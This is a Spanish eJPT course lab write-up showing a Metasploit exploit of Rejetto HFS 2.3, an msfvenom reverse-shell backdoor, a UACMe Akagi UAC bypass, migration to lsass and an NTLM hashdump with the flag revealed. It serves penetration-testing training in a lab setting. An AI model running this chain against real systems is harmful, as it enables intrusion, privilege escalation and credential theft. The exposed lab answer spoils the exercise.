---
title: "Bypass de UAC con UACMe (UAC Bypass)"
aliases:
  - "UAC Bypass"
  - "UACMe Akagi"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/windows
  - tipo/lab
lang: es
---

# 🔬 Bypass de UAC (UAC Bypass)

← [Inicio](../../../../README.md) / [eJPT](../../../README.md) / [Ataques a sistemas](../../1-system-attack.md) / [Windows Attacks](../windows-attacks.md) / **Bypass de UAC**

## Lab 1

> [!example] 🔬 [UAC Bypass: UACMe](https://attackdefense.com/challengedetailsnoauth?cid=2208)
> - IP objetivo: `10.4.19.119`
> - **Bypass de UAC**

- Algunos comandos útiles de `cmd` en Windows:

```bash
net user
net localgroup administrators
```

### Enumeración

```bash
nmap 10.4.19.119
```

```bash
PORT      STATE SERVICE
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3389/tcp  open  ms-wbt-server
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49155/tcp open  unknown
49175/tcp open  unknown
```

- Determina la información de versión del servidor web en el puerto `80`:

```bash
nmap -sV -p 80 10.4.19.119
```

```bash
80/tcp open  http    HttpFileServer httpd 2.3
```

![nmap puerto 80](assets/image-20230317102551735.png)

- La versión puede comprobarse en un navegador abriendo el enlace:
  - `http://10.4.19.119/`

### Explotación

```bash
msfconsole -q
```

- Configura la IP objetivo como **variable global RHOSTS**:

```bash
setg RHOSTS 10.4.19.119
```

```bash
search hfs
use exploit/windows/http/rejetto_hfs_exec
options
# Check other options, TARGETURI, Payload options, if necessary
exploit
```

- [Rejetto HTTP File Server (HFS) 2.3.x - Remote Command Execution](https://www.exploit-db.com/exploits/39161)
- [Metasploit rejetto_hfs_exec](https://www.rapid7.com/db/modules/exploit/windows/http/rejetto_hfs_exec/)

![Metasploit rejetto_hfs_exec](assets/image-20230317103334601.png)

- Usa comandos de `meterpreter` para obtener más información sobre el objetivo:

```bash
getuid
	Server username: VICTIM\admin

sysinfo
    Computer       : VICTIM
    OS             : Windows 2012 R2 (6.3 Build 9600).
    Architecture   : x64
    System Language: en_US
    Domain         : WORKGROUP
    Logged On Users: 2
    Meterpreter    : x86/windows
```

- Migra la sesión actual de `meterpreter` x86 a un proceso x64:

```bash
pgrep explorer
migrate 2708
```

- Obtén los privilegios del usuario `admin`:

```bash
getprivs
    Enabled Process Privileges
    ==========================
    Name
    ----
    SeChangeNotifyPrivilege
    SeIncreaseWorkingSetPrivilege
    SeShutdownPrivilege
    SeTimeZonePrivilege
    SeUndockPrivilege
```

![](assets/image-20230317104309714.png)

- Verifica si el usuario `admin` forma parte del grupo local de administradores (`Administrators`):

```bash
shell
net user
net localgroup administrators

    Alias name   administrators
    Comment   Administrators have complete and unrestricted access to the computer/domain
    Members
    -------------------------------------------------------------------------------
    admin
    Administrator
# "admin" user is a local administrator
```

![](assets/image-20230317104340214.png)

- Para ejecutar programas o tareas con privilegios elevados, es necesario realizar un *bypass* de UAC.

### Bypass de UAC y escalada de privilegios

- El ejecutable [UACMe Akagi](https://github.com/hfiref0x/UACME/tree/master/Source/Akagi) ya se encuentra presente en la máquina de ataque:

```bash
ls /root/Desktop/tools/UACME/
	Akagi64.exe
```

- Genera un *payload* de `meterpreter` con `msfvenom`:

```bash
ip -br -c a
	eth1@if162568  UP  10.10.4.2/24
```

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.4.2 LPORT=1234 -f exe > backdoor.exe
```

- Inicia una nueva sesión de `msfconsole` y configura un *listener* con `multi/handler` para recibir la conexión una vez que el *payload* se ejecute en el objetivo:
  - Establece el *payload* utilizado con `msfvenom`, es decir, `windows/meterpreter/reverse_tcp`
  - Configura la IP `LHOST` y el puerto `LPORT` de la máquina atacante según el *payload* generado con `msfvenom`

```bash
msfconsole -q
```

```bash
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.10.4.2
set LPORT 1234
run
```

- El *handler* `reverse_tcp` queda a la escucha, listo para recibir la conexión del *payload* malicioso.
- Regresa a la sesión de `meterpreter` que ya estaba abierta:

```bash
cd C:\\
mkdir Temp
cd Temp
# or use
# cd C:\\Users\\admin\\AppData\\Local\\Temp

upload /root/backdoor.exe
upload /root/Desktop/tools/UACME/Akagi64.exe
```

![](assets/image-20230317110554477.png)

- UAC impediría la ejecución directa de `backdoor.exe`.
- Ejecuta el binario `Akagi64.exe` usando el método 23 de UACMe:

```bash
Akagi64.exe 23 C:\Temp\backdoor.exe
```

![Akagi64.exe](assets/image-20230317110948134.png)

- Debería recibirse una sesión de `meterpreter` con privilegios elevados en el *listener*:

![Sesión de Meterpreter elevada recibida](assets/image-20230317111043471.png)

- Migra a un servicio de `NT AUTHORITY\SYSTEM`:

```bash
ps
ps -S lsass.exe
	692
migrate 692
```

![](assets/image-20230317111259217.png)

> [!success] 📌 **Privilegios elevados con éxito** mediante *bypass* de UAC en un sistema con Windows 2012 R2.

- Vuelca los hashes para obtener la flag:

```bash
hashdump

admin:1012:aad3b435b51404eeaad3b435b51404ee:4d6583ed4cef81c2f2ac3c88fc5f3da6:::
Administrator:500:aad3b435b51404eeaad3b435b51404ee:659c8124523a634e0ba68e64bb1d822f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

> [!success]- Revelar Flag — El hash NTLM de `admin` es: 🚩
> `4d6583ed4cef81c2f2ac3c88fc5f3da6`
